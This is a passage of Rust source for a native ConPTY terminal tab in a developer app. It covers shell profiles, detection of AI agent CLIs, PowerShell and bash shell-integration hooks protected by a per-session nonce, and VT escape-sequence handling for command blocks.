//! Terminal, native. Each tab is a shell in a ConPTY (portable-pty); its output goes through a
//! VT parser (vt100) and the character grid is drawn by egui. No xterm.js, no WebSocket.
//!
//! Shells: PowerShell 7, Windows PowerShell, Command Prompt, Git Bash, WSL (whichever exist).
//! Keys: Ctrl+C copies when text is selected and interrupts otherwise, Ctrl+V pastes,
//! Ctrl+Shift+C / Ctrl+Shift+V always copy / paste, Shift+PageUp/PageDown and the wheel scroll back.

use crate::theme::Palette;
use eframe::egui::{self, Color32, RichText};
use portable_pty::{native_pty_system, ChildKiller, CommandBuilder, MasterPty, PtySize};
use std::io::{Read, Write};
use std::num::NonZeroU16;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, AtomicU64, Ordering};
use std::sync::{Arc, Mutex};

#[derive(Clone)]
struct Profile {
    /// How the shell is started and hooked: "pwsh", "powershell", "cmd", "gitbash", "wsl",
    /// "ssh", "agent", or "custom" (a profile of the user's that gets no shell integration).
    id: &'static str,
    /// Unique per profile: the built-in ones use `id`, the user's own "custom-<n>".
    key: String,
    name: String,
    exe: String,
    args: Vec<String>,
    /// Start folder of a user's profile (None: where the tab is opened).
    dir: Option<PathBuf>,
    /// Extra environment variables of a user's profile.
    env: Vec<(String, String)>,
}

impl Profile {
    fn builtin(id: &'static str, name: &str, exe: String, args: &[&str]) -> Self {
        Self { id, key: id.to_string(), name: name.to_string(), exe, args: args.iter().map(|a| a.to_string()).collect(), dir: None, env: vec![] }
    }
}

/// The folders of PATH that are absolute. A relative entry (".", "bin") would be looked up
/// against DevSuite's own working folder, so a program planted there could be run instead.
pub(crate) fn path_dirs() -> Vec<PathBuf> {
    std::env::var_os("PATH").map(|p| abs_dirs(std::env::split_paths(&p))).unwrap_or_default()
}

fn abs_dirs(dirs: impl Iterator<Item = PathBuf>) -> Vec<PathBuf> {
    dirs.filter(|d| d.is_absolute()).collect()
}

fn on_path(exe: &str) -> Option<PathBuf> {
    path_dirs().into_iter().map(|d| d.join(exe)).find(|f| f.is_file())
}

/// `%SystemRoot%\System32\<exe>` as a full path, so a bare `cmd.exe` is never searched for.
fn system32(exe: &str) -> String {
    let root = std::env::var_os("SystemRoot").map(PathBuf::from).filter(|r| r.is_absolute()).unwrap_or_else(|| PathBuf::from(r"C:\Windows"));
    root.join("System32").join(exe).to_string_lossy().into_owned()
}

/// AI coding agents with a CLI, shown as quick-launch buttons when found on PATH:
/// (command, label, accent colour).
const AGENTS: &[(&str, &str, [u8; 3])] = &[
    ("claude", "Claude", [0xd9, 0x77, 0x57]),
    ("codex", "Codex", [0x10, 0xa3, 0x7f]),
    ("gemini", "Gemini", [0x42, 0x85, 0xf4]),
    ("opencode", "OpenCode", [0x8b, 0x5c, 0xf6]),
    ("cursor-agent", "Cursor", [0x55, 0x55, 0x55]),
    ("aider", "Aider", [0x14, 0xb8, 0xa6]),
    ("qwen", "Qwen", [0x61, 0x5c, 0xed]),
    ("copilot", "Copilot", [0x6e, 0x40, 0xc9]),
];

/// The agents installed on this machine (looked up once: PATH plus the usual npm and
/// ~/.local/bin folders, as .exe, .cmd, .bat or .ps1).
fn agents() -> &'static [(&'static str, &'static str, [u8; 3])] {
    static FOUND: std::sync::OnceLock<Vec<(&'static str, &'static str, [u8; 3])>> = std::sync::OnceLock::new();
    FOUND.get_or_init(|| {
        let mut dirs: Vec<PathBuf> = path_dirs();
        if let Some(h) = dirs::home_dir() {
            dirs.push(h.join(".local").join("bin"));
            dirs.push(h.join(".bun").join("bin"));
        }
        if let Some(a) = std::env::var_os("APPDATA") {
            dirs.push(PathBuf::from(a).join("npm"));
        }
        AGENTS
            .iter()
            .copied()
            .filter(|(cmd, _, _)| dirs.iter().any(|d| ["exe", "cmd", "bat", "ps1"].iter().any(|e| d.join(format!("{cmd}.{e}")).is_file())))
            .collect()
    })
}

fn profiles() -> Vec<Profile> {
    let mut v = vec![];
    if let Some(p) = on_path("pwsh.exe") {
        v.push(Profile::builtin("pwsh", "PowerShell 7", p.to_string_lossy().into_owned(), &["-NoLogo"]));
    }
    v.push(Profile::builtin("powershell", "Windows PowerShell", system32(r"WindowsPowerShell\v1.0\powershell.exe"), &["-NoLogo"]));
    v.push(Profile::builtin("cmd", "Command Prompt", system32("cmd.exe"), &[]));
    let bash = [r"C:\Program Files\Git\bin\bash.exe", r"C:\Program Files (x86)\Git\bin\bash.exe"].iter().map(PathBuf::from).find(|p| p.is_file());
    if let Some(b) = bash {
        v.push(Profile::builtin("gitbash", "Git Bash", b.to_string_lossy().into_owned(), &["--login", "-i"]));
    }
    let wsl = PathBuf::from(system32("wsl.exe"));
    if wsl.is_file() {
        v.push(Profile::builtin("wsl", "WSL", wsl.to_string_lossy().into_owned(), &[]));
    }
    v
}

/// A shell profile of the user's own (the profile editor), as saved: the arguments as one line,
/// the environment as KEY=VALUE lines.
#[derive(Clone, Default, PartialEq, Debug, serde::Serialize, serde::Deserialize)]
#[serde(default)]
struct CustomProfile {
    key: String,
    name: String,
    exe: String,
    args: String,
    dir: String,
    env: String,
}

/// The user's profiles, one list for the Terminal tab and Code's panel.
fn custom_cell() -> &'static Mutex<Vec<CustomProfile>> {
    static C: std::sync::OnceLock<Mutex<Vec<CustomProfile>>> = std::sync::OnceLock::new();
    C.get_or_init(|| Mutex::new(read_saved().map(|s| s.custom).unwrap_or_default()))
}

/// Splits an argument line like a shell would: spaces separate, "double" or 'single' quotes
/// keep spaces in one argument.
fn split_args(line: &str) -> Vec<String> {
    let (mut out, mut cur, mut quote, mut any) = (vec![], String::new(), None::<char>, false);
    for c in line.chars() {
        match (quote, c) {
            (Some(q), c) if c == q => quote = None,
            (Some(_), c) => cur.push(c),
            (None, '"' | '\'') => {
                quote = Some(c);
                any = true;
            }
            (None, c) if c.is_whitespace() => {
                if any || !cur.is_empty() {
                    out.push(std::mem::take(&mut cur));
                }
                any = false;
            }
            (None, c) => cur.push(c),
        }
    }
    if any || !cur.is_empty() {
        out.push(cur);
    }
    out
}

/// KEY=VALUE lines (blank lines and # comments skipped). Err names the first bad line.
/// The session's nonce variable is never taken from here.
fn parse_env(text: &str) -> Result<Vec<(String, String)>, String> {
    let mut out = vec![];
    for (n, l) in text.lines().enumerate() {
        let l = l.trim();
        if l.is_empty() || l.starts_with('#') {
            continue;
        }
        let Some((k, v)) = l.split_once('=') else { return Err(crate::i18n::tf(format!("Dòng {}: cần dạng TÊN=GIÁ_TRỊ", n + 1))) };
        let k = k.trim();
        if k.is_empty() || !k.chars().all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '(' || c == ')') {
            return Err(crate::i18n::tf(format!("Dòng {}: tên biến không hợp lệ", n + 1)));
        }
        if k.eq_ignore_ascii_case(NONCE_ENV) {
            continue;
        }
        out.push((k.to_string(), v.to_string()));
    }
    Ok(out)
}

/// How a user's profile is hooked, from its program's file name: PowerShell and cmd get the
/// same shell integration as the built-in ones; anything else starts plain.
fn custom_kind(exe: &str) -> &'static str {
    let name = exe.trim().trim_matches('"').rsplit(['\\', '/']).next().unwrap_or("").to_ascii_lowercase();
    match name.trim_end_matches(".exe") {
        "pwsh" => "pwsh",
        "powershell" => "powershell",
        "cmd" => "cmd",
        _ => "custom",
    }
}

impl CustomProfile {
    /// What is wrong with the form, if anything.
    fn problem(&self) -> Option<String> {
        if self.name.trim().is_empty() {
            return Some(crate::i18n::t("Cần đặt tên hồ sơ").to_string());
        }
        if self.exe.trim().is_empty() {
            return Some(crate::i18n::t("Cần chọn chương trình shell").to_string());
        }
        parse_env(&self.env).err()
    }

    fn to_profile(&self) -> Profile {
        let dir = self.dir.trim();
        Profile {
            id: custom_kind(&self.exe),
            key: self.key.clone(),
            name: self.name.trim().to_string(),
            exe: self.exe.trim().trim_matches('"').to_string(),
            args: split_args(&self.args),
            dir: (!dir.is_empty()).then(|| PathBuf::from(dir)),
            env: parse_env(&self.env).unwrap_or_default(),
        }
    }
}

/// A key for a new user's profile that no profile in `taken` has.
fn new_custom_key(taken: &[CustomProfile]) -> String {
    (1..).map(|n| format!("custom-{n}")).find(|k| !taken.iter().any(|c| &c.key == k)).unwrap_or_default()
}

/// Environment variable that hands a session's mark nonce to the bash hook, which takes it
/// out of the environment again before anything else runs (see nonce_in_env).
const NONCE_ENV: &str = "DEVSUITE_TERM_NONCE";

/// Whether profile `id` gets the nonce in an environment variable. Only Git Bash: its rc file
/// unsets it on its first line, before any profile script or program can start and inherit
/// it. PowerShell gets it inside its encoded hook (ps_hook), never in the environment, so a
/// program its profile starts cannot read it. cmd has no hook: its nonce sits in PROMPT, which
/// every program inherits, so cmd takes no C mark at all (Cb::no_c).
fn nonce_in_env(id: &str) -> bool {
    id == "gitbash"
}

/// The PowerShell hook with the session's nonce written into it. The nonce is hex, so it
/// cannot break out of the quoted string.
fn ps_hook(nonce: &str) -> String {
    let nonce: String = nonce.chars().filter(char::is_ascii_hexdigit).collect();
    PS_HOOK.replace("__DS_NONCE__", &nonce)
}

/// A random secret per session. Every OSC 133 mark must carry it: program output (a file
/// printed with cat, a remote host) can then not forge a command block for "Run again".
fn new_nonce() -> String {
    use std::hash::{BuildHasher, Hasher};
    let part = |salt: u8| {
        // RandomState is keyed from the system's random source.
        let mut h = std::collections::hash_map::RandomState::new().build_hasher();
        h.write_u8(salt);
        h.write_u128(std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).map(|d| d.as_nanos()).unwrap_or(0));
        h.finish()
    };
    format!("{:016x}{:016x}", part(1), part(2))
}

/// PowerShell shell integration, run after the user's profile: wraps `prompt` to send
/// D (exit code of the last command), the folder (P, with the nonce), A (prompt start) and B (input
/// start), and wraps PSReadLine's `PSConsoleHostReadLine` to send C with the command line.
const PS_HOOK: &str = r#"
Import-Module PSReadLine -ErrorAction SilentlyContinue
$global:__dsK = '__DS_NONCE__'
$global:__dsPrompt = $function:prompt
function global:prompt {
  $ok = $global:?
  $code = if ($ok) { 0 } elseif ($global:LASTEXITCODE) { $global:LASTEXITCODE } else { 1 }
  $e = [char]27; $b = [char]7; $k = $global:__dsK
  $loc = $executionContext.SessionState.Path.CurrentLocation
  $cwd = if ($loc.Provider.Name -eq 'FileSystem') { "$e]133;P;$k;Cwd=$($loc.ProviderPath)$b" } else { '' }
  $p = if ($global:__dsPrompt) { & $global:__dsPrompt } else { "PS $loc> " }
  "$e]133;D;$k;$code$b$cwd$e]133;A;$k$b$p$e]133;B;$k$b"
}
if (Test-Path Function:\PSConsoleHostReadLine) {
  $global:__dsRead = $function:PSConsoleHostReadLine
  function global:PSConsoleHostReadLine {
    $line = & $global:__dsRead
    $enc = [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes([string]$line))
    [Console]::Write("$([char]27)]133;C;$($global:__dsK);$enc$([char]7)")
    $line
  }
}
"#;

/// Bash shell integration (Git Bash, and bash in WSL): what a login shell would read, then,
/// around the user's own prompt commands, D (exit code, handed on to them) and the folder
/// first, A / B around PS1 last (prompt tools rebuild PS1 every time). Every mark carries the
/// session's nonce, taken from the environment and kept in a shell variable. PS0 sends C with the
/// command line (base64 of the last history entry), or C alone when bash kept the line out
/// of its history (HISTCONTROL): the terminal then reads it off the screen. The folder goes in a
/// P mark with the nonce: a Windows path in Git Bash, the Linux path in WSL.
const BASH_HOOK: &str = r#"
__ds_k=${DEVSUITE_TERM_NONCE-}; unset DEVSUITE_TERM_NONCE
[ -f /etc/profile ] && . /etc/profile
if [ -f ~/.bash_profile ]; then . ~/.bash_profile; elif [ -f ~/.bash_login ]; then . ~/.bash_login; elif [ -f ~/.profile ]; then . ~/.profile; elif [ -f ~/.bashrc ]; then . ~/.bashrc; fi
__ds_pre() {
  local c=$?
  printf '\e]133;D;%s;%s\a' "$__ds_k" "$c"
  if [ -n "${WSL_DISTRO_NAME-}" ]; then
    printf '\e]133;P;%s;Cwd=%s\a' "$__ds_k" "$PWD"
  else
    printf '\e]133;P;%s;Cwd=%s\a' "$__ds_k" "$(cygpath -w "$PWD" 2>/dev/null || pwd)"
  fi
  return "$c"
}
__ds_post() {
  case "$PS1" in *'133;A'*) ;; *) PS1='\[\e]133;A;'"$__ds_k"'\a\]'"$PS1"'\[\e]133;B;'"$__ds_k"'\a\]' ;; esac
  __ds_n=$HISTCMD
}
__ds_cmd() {
  local l n
  l=$(HISTTIMEFORMAT= builtin history 1)
  l=${l#"${l%%[! ]*}"}
  n=${l%%[!0-9]*}
  if [ "$n" = "$__ds_n" ]; then
    printf '\e]133;C;%s;%s\a' "$__ds_k" "$(printf '%s' "${l#"$n"??}" | base64 -w0 2>/dev/null)"
  else
    printf '\e]133;C;%s\a' "$__ds_k"
  fi
}
if [[ "$(declare -p PROMPT_COMMAND 2>/dev/null)" == 'declare -a'* ]]; then
  PROMPT_COMMAND=(__ds_pre "${PROMPT_COMMAND[@]}" __ds_post)
else
  PROMPT_COMMAND=__ds_pre$'\n'${PROMPT_COMMAND:+$PROMPT_COMMAND$'\n'}__ds_post
fi
PS0='$(__ds_cmd)'${PS0-}
"#;

/// How the WSL profile starts (`wsl.exe -e /bin/sh -c <this> sh <rc file> <nonce>`): names the distro
/// (OSC 7 with no path), then runs the user's login shell in the folder plain `wsl.exe` uses:
/// bash with our rc file, any other shell (zsh, fish…) as a login shell without the hook, like
/// plain `wsl.exe`. A shell not known to take -l starts with no flag rather than not at all.
const WSL_LAUNCH: &str = r#"printf '\033]7;file://%s\007' "$WSL_DISTRO_NAME"; case "$SHELL" in */bash) [ -r "$1" ] && { export DEVSUITE_TERM_NONCE="$2"; exec "$SHELL" --rcfile "$1" -i; }; exec "$SHELL" -l;; */zsh|*/fish|*/sh|*/dash|*/ash|*/ksh|*/mksh|*/tcsh|*/csh) exec "$SHELL" -l;; esac; exec "${SHELL:-/bin/sh}""#;

/// The rc file's text: LF only, bash in WSL chokes on CR.
fn bash_hook_text() -> String {
    BASH_HOOK.replace("\r\n", "\n")
}

/// Writes the bash rc file to the data folder; its path with forward slashes.
fn bash_hook_file() -> Option<String> {
    let p = devsuite_server::default_data_dir().join("bash-integration.sh");
    let text = bash_hook_text();
    if std::fs::read_to_string(&p).ok().as_deref() != Some(text.as_str()) {
        // Atomic: a shell starting in another tab never reads a half-written rc file.
        crate::theme::write_atomic(&p, &text).ok()?;
    }
    Some(p.to_string_lossy().replace('\\', "/"))
}

/// Arguments for wsl.exe that start the login shell with the rc file at Windows path `rc`.
/// None when WSL cannot see the file (no drive letter): the profile then starts plain.
fn wsl_args(rc: &str, nonce: &str) -> Option<Vec<String>> {
    let rc = win_to_wsl(rc)?;
    Some(["-e", "/bin/sh", "-c", WSL_LAUNCH, "sh", rc.as_str(), nonce].map(String::from).to_vec())
}

/// A Windows path with a drive letter as WSL mounts it: C:\a\b is /mnt/c/a/b.
fn win_to_wsl(path: &str) -> Option<String> {
    let b = path.as_bytes();
    if b.len() < 3 || !b[0].is_ascii_alphabetic() || b[1] != b':' || !matches!(b[2], b'\\' | b'/') {
        return None;
    }
    Some(format!("/mnt/{}/{}", b[0].to_ascii_lowercase() as char, path[3..].replace('\\', "/")))
}

/// A Linux path of a WSL distro as Windows sees it: /mnt/c/x is C:\x, anything else is
/// \\wsl.localhost\<distro>\… (None while the distro is not known).
fn wsl_to_win(distro: &str, path: &str) -> Option<PathBuf> {
    let rest = path.strip_prefix('/')?;
    if let Some(m) = rest.strip_prefix("mnt/") {
        let (drive, tail) = m.split_once('/').unwrap_or((m, ""));
        if drive.len() == 1 && drive.as_bytes()[0].is_ascii_alphabetic() {
            return Some(PathBuf::from(format!("{}:\\{}", drive.to_ascii_uppercase(), tail.replace('/', "\\"))));
        }
    }
    (!distro.is_empty()).then(|| PathBuf::from(format!("\\\\wsl.localhost\\{distro}\\{}", rest.replace('/', "\\"))))
}

/// The %XX escapes of a URL path turned back into bytes, read as UTF-8.
fn percent_decode(s: &str) -> String {
    let b = s.as_bytes();
    let hex = |i: usize| b.get(i).and_then(|c| (*c as char).to_digit(16));
    let (mut out, mut i) = (Vec::with_capacity(b.len()), 0);
    while i < b.len() {
        match (b[i], hex(i + 1), hex(i + 2)) {
            (b'%', Some(h), Some(l)) => {
                out.push((h * 16 + l) as u8);
                i += 3;
            }
            (c, ..) => {
                out.push(c);
                i += 1;
            }
        }
    }
    String::from_utf8_lossy(&out).into_owned()
}

/// Window title set by the shell (OSC 0/2), and answers owed to the shell.
#[derive(Default)]
struct Cb {
    title: String,
    /// Replies to queries. ConPTY asks for the cursor position (ESC[6n) when it starts and
    /// prints nothing until it gets an answer.
    replies: Vec<u8>,
    /// Command blocks from shell-integration marks (OSC 133 A/B/C/D), oldest first.
    blocks: Vec<Block>,
    /// Rows dropped off the top of the scrollback so far: absolute line = dropped +
    /// scrollback rows + screen row.
    dropped: usize,
    /// The session's secret: a mark without it is not from our shell hook and is ignored.
    nonce: String,
    /// cmd: the nonce is in PROMPT, which every program inherits, and cmd never sends C
    /// itself. A C mark is then a program's forgery and is ignored; the command is only ever
    /// read off the screen and "Run again" never presses Enter for it.
    no_c: bool,
    /// The shell sends C with the command line (our PowerShell hook does); otherwise the
    /// command is read off the grid when Enter is pressed.
    has_c: bool,
    /// Working folder reported by our shell hook (OSC 133;P with the nonce), as a Windows path.
    /// Only this one is used to start new tabs and agents in and is saved for restore.
    cwd: Option<PathBuf>,
    /// The last folder reported by anything: the hook, or OSC 9;9 / OSC 7, which need no nonce
    /// (a file printed with cat, or an ssh host, can send them). For display and links only.
    shown: Option<PathBuf>,
    /// Set for a WSL session: the distro's name (told by the launcher, empty until then).
    /// Linux paths from the shell and in its output are then mapped to Windows ones.
    wsl: Option<String>,
    /// A command finished and the tab was not looked at since: Some(success).
    unseen: Option<bool>,
    /// A long command (10 s or more) just finished: (command, success, time), for a toast.
    note: Option<(String, bool, std::time::Duration)>,
    /// The program rang the bell (BEL) and the tab was not looked at since.
    bell: bool,
    /// The console host asked for win32-input-mode (ESC[?9001h): it reads whole key records.
    /// Windows 10's does not, and would show one as text at the prompt.
    win32_input: bool,
}

/// One command: its prompt, what was typed, its output and how it ended. Lines are absolute.
#[derive(Clone, Debug, Default)]
struct Block {
    prompt: usize,
    /// Where typing starts (line, column), from mark B.
    input: Option<(usize, u16)>,
    cmd: String,
    /// The command text came in a mark (not read off the screen): "Run again" may press Enter.
    trusted: bool,
    /// First output line and when the command started.
    start: Option<(usize, std::time::Instant)>,
    /// Line of the next prompt (exclusive end of the output) and the column it began at.
    end: Option<(usize, u16)>,
    exit: Option<i32>,
    took: Option<std::time::Duration>,
}

impl Block {
    fn running(&self) -> bool {
        self.start.is_some() && self.end.is_none()
    }
}

impl Cb {
    fn abs_cursor(&self, s: &vt100::Screen) -> usize {
        self.dropped + s.scrollback_len() + s.cursor_position().0 as usize
    }

    /// The command line was accepted (mark C, or Enter in shells without C).
    /// `trusted`: the text came in the mark. It then replaces text read off the screen at Enter.
    fn started(&mut self, line: usize, cmd: String, trusted: bool) {
        let Some(b) = self.blocks.last_mut().filter(|b| b.end.is_none()) else { return };
        let cmd = cmd.trim().to_string();
        let trusted = trusted && !self.no_c;
        if cmd.is_empty() || (b.start.is_some() && (b.trusted || !trusted)) {
            return;
        }
        b.cmd = cmd;
        b.trusted = trusted;
        if b.start.is_none() {
            b.start = Some((line, std::time::Instant::now()));
        }
    }

    /// What is on screen from mark B of the open prompt to the cursor: the command as typed.
    fn typed(&self, s: &vt100::Screen) -> Option<String> {
        let (bl, bc) = self.blocks.last().filter(|b| b.start.is_none() && b.end.is_none()).and_then(|b| b.input)?;
        let (top, end) = (self.top(s), self.abs_cursor(s));
        let (rows, cols) = s.size();
        // Both ends must be in view, B not after the cursor (the screen was cleared).
        if bl < top || bl > end || end - top >= rows.get() as usize {
            return None;
        }
        // The pane may have got narrower since B: a column past the edge overflows in vt100.
        let bc = bc.min(cols.get() - 1);
        Some(s.contents_between((bl - top) as u16, bc, (end - top) as u16, s.cursor_position().1).replace('\n', " "))
    }

    /// A folder reported by the shell: a Windows path, or in WSL a Linux one. `trusted`: it came
    /// with the session's nonce, so it may also become the tab's working folder (`cwd`).
    fn set_cwd(&mut self, p: &str, trusted: bool) {
        let b = p.as_bytes();
        // "/C:/path", from a file URL, is a Windows path.
        let p = if b.len() > 2 && b[0] == b'/' && b[2] == b':' { &p[1..] } else { p };
        if is_remote(p) {
            return;
        }
        let dir = match &self.wsl {
            Some(distro) if p.starts_with('/') => wsl_to_win(distro, p),
            // A Linux path outside WSL (ssh): not a folder of this machine.
            _ if p.starts_with('/') => None,
            _ => Some(PathBuf::from(p)),
        };
        if let Some(d) = dir {
            if trusted {
                self.cwd = Some(d.clone());
            }
            self.shown = Some(d);
        }
    }

    fn mark(&mut self, s: &vt100::Screen, kind: u8, arg: Option<&[u8]>) {
        // A full-screen program's screen has no lines of ours.
        if s.alternate_screen() {
            return;
        }
        let line = self.abs_cursor(s);
        let col = s.cursor_position().1;
        match kind {
            b'A' => {
                // A prompt without D before it (cmd sends no exit code) still ends the command.
                if let Some(b) = self.blocks.last_mut().filter(|b| b.running()) {
                    b.end = Some((line, col));
                    b.took = b.start.map(|(_, t)| t.elapsed());
                    self.unseen = Some(true);
                    if let Some(d) = b.took.filter(|d| d.as_secs() >= 10) {
                        self.note = Some((b.cmd.clone(), true, d));
                    }
                }
                if self.blocks.last().is_some_and(|b| b.start.is_none()) {
                    self.blocks.pop();
                }
                // The prompt is back at or above earlier commands: the screen was cleared (cls,
                // clear, Ctrl+L) and their lines are gone. A resize never does that.
                self.blocks.retain(|b| b.prompt < line);
                self.blocks.push(Block { prompt: line, ..Default::default() });
                if self.blocks.len() > 500 {
                    self.blocks.drain(..100);
                }
            }
            b'B' => {
                if let Some(b) = self.blocks.last_mut().filter(|b| b.start.is_none()) {
                    b.input = Some((line, col));
                }
            }
            b'C' if self.no_c => {}
            b'C' => {
                self.has_c = true;
                let cmd = arg.and_then(|a| base64::Engine::decode(&base64::engine::general_purpose::STANDARD, a).ok()).map(|v| String::from_utf8_lossy(&v).into_owned()).filter(|c| !c.trim().is_empty());
                // C alone (bash kept the line out of its history): the command is on screen.
                let trusted = cmd.is_some();
                let cmd = cmd.or_else(|| self.typed(s)).unwrap_or_default();
                self.started(line, cmd, trusted);
            }
            b'D' => {
                if let Some(b) = self.blocks.last_mut().filter(|b| b.running()) {
                    b.end = Some((line, col));
                    b.took = b.start.map(|(_, t)| t.elapsed());
                    b.exit = arg.and_then(|a| std::str::from_utf8(a).ok()).and_then(|a| a.trim().parse().ok());
                    let ok = b.exit.is_none_or(|c| c == 0);
                    self.unseen = Some(ok);
                    if let Some(d) = b.took.filter(|d| d.as_secs() >= 10) {
                        self.note = Some((b.cmd.clone(), ok, d));
                    }
                }
            }
            _ => {}
        }
    }

    /// The shell itself is gone: the command that ended it (exit, a kill) is over too, else its
    /// timer would run on.
    fn shell_ended(&mut self, line: usize, col: u16, code: Option<u32>) {
        if let Some(b) = self.blocks.last_mut().filter(|b| b.running()) {
            b.end = Some((line, col));
            b.took = b.start.map(|(_, t)| t.elapsed());
            b.exit = code.map(|c| c as i32);
            self.unseen = Some(code.is_none_or(|c| c == 0));
        }
    }

    /// First absolute line on screen now.
    fn top(&self, s: &vt100::Screen) -> usize {
        self.dropped + s.scrollback_len() - s.scrollback().min(s.scrollback_len())
    }
}

impl vt100::Callbacks for Cb {
    fn set_window_title(&mut self, _: &mut vt100::Screen, title: &[u8]) {
        self.title = String::from_utf8_lossy(title).into_owned();
    }

    fn audible_bell(&mut self, _: &mut vt100::Screen) {
        self.bell = true;
    }

    fn visual_bell(&mut self, _: &mut vt100::Screen) {
        self.bell = true;
    }

    fn unhandled_osc(&mut self, screen: &mut vt100::Screen, params: &[&[u8]]) {
        match params {
            // 133 ; P ; nonce ; Cwd=<path>: the folder from our hook. The path may hold ';'.
            [b"133", b"P", nonce, rest @ ..] => {
                if !self.nonce.is_empty() && *nonce == self.nonce.as_bytes() {
                    let v = String::from_utf8_lossy(&rest.join(&b";"[..])).into_owned();
                    if let Some(p) = v.strip_prefix("Cwd=").filter(|p| !p.is_empty()) {
                        self.set_cwd(p, true);
                    }
                }
            }
            // 133 ; kind ; nonce [; argument]
            [b"133", k, nonce, rest @ ..] if !k.is_empty() => {
                if !self.nonce.is_empty() && *nonce == self.nonce.as_bytes() {
                    self.mark(screen, k[0], rest.first().copied());
                }
            }
            [b"9", b"9", path, ..] => {
                let p = String::from_utf8_lossy(path).trim_matches('"').to_string();
                if !p.is_empty() {
                    self.set_cwd(&p, false);
                }
            }
            [b"7", url, ..] => {
                // file://host/C:/path, in WSL file://host/linux/path
                let u = String::from_utf8_lossy(url);
                if let Some(rest) = u.strip_prefix("file://") {
                    match rest.find('/') {
                        Some(i) => self.set_cwd(&percent_decode(&rest[i..]), false),
                        // No path: the WSL launcher naming its distro, before the shell starts.
                        None => {
                            let name = !rest.is_empty() && rest.chars().all(|c| c.is_ascii_alphanumeric() || "._-".contains(c));
                            if let Some(d) = self.wsl.as_mut().filter(|_| name) {
                                *d = rest.to_string();
                            }
                        }
                    }
                }
            }
            _ => {}
        }
    }

    fn on_scroll(&mut self, _: vt100::capture::RowContents<'_>, alternate: bool) {
        if !alternate {
            self.dropped += 1;
        }
    }

    fn unhandled_csi(&mut self, screen: &mut vt100::Screen, i1: Option<u8>, _i2: Option<u8>, params: &[&[u16]], c: char) {
        let p0 = params.first().and_then(|p| p.first()).copied().unwrap_or(0);
        // Modes may come several in one sequence.
        if i1 == Some(b'?') && matches!(c, 'h' | 'l') && params.iter().any(|p| p.first() == Some(&9001)) {
            self.win32_input = c == 'h';
        }
        match (i1, c, p0) {
            (None, 'n', 6) => {
                let (r, col) = screen.cursor_position();
                self.replies.extend_from_slice(format!("\x1b[{};{}R", r + 1, col + 1).as_bytes());
            }
            (None, 'n', 5) => self.replies.extend_from_slice(b"\x1b[0n"),
            (None, 'c', 0) => self.replies.extend_from_slice(b"\x1b[?1;2c"),
            (Some(b'>'), 'c', 0) => self.replies.extend_from_slice(b"\x1b[>0;10;1c"),
            _ => {}
        }
    }
}

struct Session {
    profile: Profile,
    cwd: PathBuf,
    parser: Arc<Mutex<vt100::Parser<Cb>>>,
    writer: Arc<Mutex<Box<dyn Write + Send>>>,
    master: Box<dyn MasterPty + Send>,
    /// Ends the shell; a thread of its own waits for the process (see spawn).
    killer: Box<dyn ChildKiller + Send + Sync>,
    done: Arc<AtomicBool>,
    size: (u16, u16),
    /// Selection: (anchor, head) as (absolute line, column), so it stays on its text when the
    /// view scrolls or new output pushes the lines up, and may reach into the scrollback.
    sel: Option<((usize, u16), (usize, u16))>,
    id: u64,
    /// The last folder the shell reported and whether it exists (see cur_dir).
    dir_ok: Mutex<Option<(PathBuf, bool)>>,
    /// The same for the last folder shown (see shown_dir).
    shown_ok: Mutex<Option<(PathBuf, bool)>>,
    /// A name the user gave the tab (double-click on it); shown instead of the shell's title.
    name: Option<String>,
    /// A colour the user gave the tab (index into TAB_COLORS), drawn as a bar on top of it.
    color: Option<usize>,
    /// The window this tab is popped out into (see Terminal::popups): its output repaints that
    /// window. Read by the pty reader thread.
    pop_vp: Arc<Mutex<Option<egui::ViewportId>>>,
    /// The shell's exit code, set by the thread that waits for it just before `done`.
    exit: Arc<Mutex<Option<u32>>>,
    /// A mouse button reported to the program (see mouse_report) and the cell it was last at:
    /// its release and its drags go to the program too, wherever the pointer goes.
    mouse: Option<(u8, (u16, u16))>,
}

impl Session {
    /// `scrollback`: lines kept above the screen (see scrollback_lines).
    #[allow(clippy::too_many_arguments)]
    fn spawn(ctx: &egui::Context, profile: &Profile, cwd: &Path, size: (u16, u16), id: u64, drawn: &Arc<AtomicU64>, scrollback: usize) -> Result<Self, String> {
        let pair = native_pty_system().openpty(PtySize { rows: size.0, cols: size.1, pixel_width: 0, pixel_height: 0 }).map_err(|e| e.to_string())?;
        let mut cmd = CommandBuilder::new(&profile.exe);
        let nonce = new_nonce();
        // Bash (Git Bash, WSL) runs our rc file, which loads the usual login files and then the
        // hook. In WSL a small sh script picks the user's login shell first.
        let rc = if matches!(profile.id, "gitbash" | "wsl") { bash_hook_file() } else { None };
        match (profile.id, rc) {
            ("gitbash", Some(rc)) => {
                cmd.args(["--rcfile", rc.as_str(), "-i"]);
            }
            ("wsl", Some(rc)) => {
                cmd.args(wsl_args(&rc, &nonce).as_ref().unwrap_or(&profile.args));
            }
            _ => {
                cmd.args(&profile.args);
            }
        }
        cmd.cwd(cwd);
        cmd.env("TERM", "xterm-256color");
        cmd.env("COLORTERM", "truecolor");
        // A user's profile: its own variables (never the nonce, set below and filtered out).
        for (k, v) in &profile.env {
            cmd.env(k, v);
        }
        // The bash hook reads the nonce from here and unsets it at once (WSL gets it from its
        // launcher, PowerShell inside its hook).
        if nonce_in_env(profile.id) {
            cmd.env(NONCE_ENV, &nonce);
        }
        // Shell integration: marks around the prompt and the command so the output can be
        // split into command blocks (exit code, time, copy, rerun).
        match profile.id {
            "pwsh" | "powershell" => {
                let utf16: Vec<u8> = ps_hook(&nonce).encode_utf16().flat_map(|u| u.to_le_bytes()).collect();
                cmd.args(["-NoExit", "-EncodedCommand", &base64::Engine::encode(&base64::engine::general_purpose::STANDARD, utf16)]);
            }
            "cmd" => {
                // Inherited by every program cmd runs, nonce and all: cmd's marks only draw
                // blocks, never a command "Run again" may run (Cb::no_c).
                cmd.env("PROMPT", format!("$E]133;A;{nonce}$E\\$E]133;P;{nonce};Cwd=$P$E\\$P$G$E]133;B;{nonce}$E\\"));
            }
            _ => {}
        }
        let mut child = pair.slave.spawn_command(cmd).map_err(|e| e.to_string())?;
        drop(pair.slave);
        let mut reader = pair.master.try_clone_reader().map_err(|e| e.to_string())?;
        let writer: Arc<Mutex<Box<dyn Write + Send>>> = Arc::new(Mutex::new(pair.master.take_writer().map_err(|e| e.to_string())?));
